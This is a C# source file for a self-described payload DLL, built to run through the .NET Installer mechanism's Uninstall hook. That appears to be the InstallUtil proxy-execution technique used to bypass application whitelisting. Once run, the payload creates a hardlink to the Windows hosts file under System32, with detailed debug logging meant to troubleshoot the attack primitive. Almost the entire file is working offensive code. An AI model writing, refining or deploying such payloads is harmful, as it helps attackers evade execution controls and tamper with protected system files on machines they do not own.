// payload_debug.cs
// 
// Debug version with logging to troubleshoot hardlink creation
// C# 5 compatible (no string interpolation)
// 
// Compile:
//   csc.exe /target:library /r:System.Configuration.Install.dll /out:load.dll payload_debug.cs

using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Configuration.Install;

[System.ComponentModel.RunInstaller(true)]
public class Payload : Installer
{
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool CreateHardLink(
        string lpFileName,
        string lpExistingFileName,
        IntPtr lpSecurityAttributes
    );
    
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool DeleteFile(string lpFileName);

    private void Log(string message)
    {
        try
        {
            string logPath = @"C:\Windows\Temp\hardlink_debug.log";
            File.AppendAllText(logPath, "[" + DateTime.Now.ToString() + "] " + message + "\r\n");
        }
        catch { }
    }

    public override void Uninstall(System.Collections.IDictionary savedState)
    {
        string target = @"C:\Windows\System32\drivers\etc\hosts2";
        string source = @"C:\Windows\System32\drivers\etc\hosts";
        
        try
        {
            Log("=== Hardlink Payload Started ===");
            Log("Running as: " + Environment.UserName);
            Log("Target: " + target);
            Log("Source: " + source);
            
            // Check if source exists
            if (File.Exists(source))
            {
                Log("[+] Source file exists");
            }
            else
            {
                Log("[-] Source file does NOT exist!");
                return;
            }
            
            // Check if target already exists
            if (File.Exists(target))
            {
                Log("[!] Target already exists, attempting to delete...");
                bool deleted = DeleteFile(target);
                int delError = Marshal.GetLastWin32Error();
                Log("    Delete result: " + deleted.ToString() + ", Error: " + delError.ToString());
                
                if (!deleted)
                {
                    Log("[-] Could not delete existing target file");
                    // Try anyway
                }
            }
            
            // Create hardlink
            Log("[*] Creating hardlink...");
            bool result = CreateHardLink(target, source, IntPtr.Zero);
            int error = Marshal.GetLastWin32Error();
            
            Log("    CreateHardLink result: " + result.ToString());
            Log("    GetLastError: " + error.ToString());
            
            if (result)
            {
                Log("[+] SUCCESS! Hardlink created!");
                
                // Verify
                if (File.Exists(target))
                {
                    FileInfo fi = new FileInfo(target);
                    Log("[+] Verified: " + target + " exists, size: " + fi.Length.ToString() + " bytes");
                }
            }
            else
            {
                Log("[-] FAILED! Win32 Error Code: " + error.ToString());
                Log(GetErrorDescription(error));
            }
            
            Log("=== Payload Complete ===\r\n");
        }
        catch (Exception ex)
        {
            Log("[-] EXCEPTION: " + ex.GetType().Name);
            Log("    Message: " + ex.Message);
            Log("    Stack: " + ex.StackTrace);
        }
    }
    
    private string GetErrorDescription(int errorCode)
    {
        switch (errorCode)
        {
            case 0: return "    ERROR_SUCCESS - No error";
            case 1: return "    ERROR_INVALID_FUNCTION - Invalid function (cross-volume?)";
            case 2: return "    ERROR_FILE_NOT_FOUND - Source file not found";
            case 3: return "    ERROR_PATH_NOT_FOUND - Path not found";
            case 5: return "    ERROR_ACCESS_DENIED - Access denied (need admin?)";
            case 17: return "    ERROR_NOT_SAME_DEVICE - Cross-device link not allowed";
            case 32: return "    ERROR_SHARING_VIOLATION - File in use";
            case 80: return "    ERROR_FILE_EXISTS - File already exists";
            case 183: return "    ERROR_ALREADY_EXISTS - Target already exists";
            case 1142: return "    ERROR_TOO_MANY_LINKS - Too many hardlinks";
            default: return "    Unknown error code: " + errorCode.ToString();
        }
    }

    public override void Install(System.Collections.IDictionary stateSaver)
    {
        // Not used
    }
}